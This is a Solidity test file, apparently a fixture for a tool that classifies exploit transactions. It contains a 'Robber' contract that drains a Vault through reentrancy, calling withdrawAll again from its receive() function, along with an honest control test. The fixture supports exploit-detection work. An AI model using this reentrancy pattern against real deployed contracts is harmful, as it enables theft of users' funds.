// SPDX-License-Identifier: MIT
pragma solidity 0.8.20;
import "./Common.sol";
/// A genuine exploit through an attacker contract (calls into scope at depth 2 and 3 from a helper the attacker made):
/// it must not be called privileged. Same state-changing calls as Clean.test_drain, so it merges with that promotion.
contract Robber {
    Vault v; uint256 n;
    function rob(Vault x, uint256 k) external payable { v = x; n = k; x.deposit{value: msg.value}(); x.withdrawAll(); }
    receive() external payable { if (n > 0) { n--; v.withdrawAll(); } }
}
contract Reenter is Common {
    function test_reenter() public { Vault v = _deployDefaults(); (, address attacker) = _seed(v);
        vm.prank(attacker); Robber r = new Robber(); vm.deal(attacker, 1 ether); vm.prank(attacker); r.rob{value: 1 ether}(v, 3); }
    function test_reenter_control() public { Vault v = _deployDefaults(); (, address attacker) = _seed(v); _honest(v, attacker); }
}
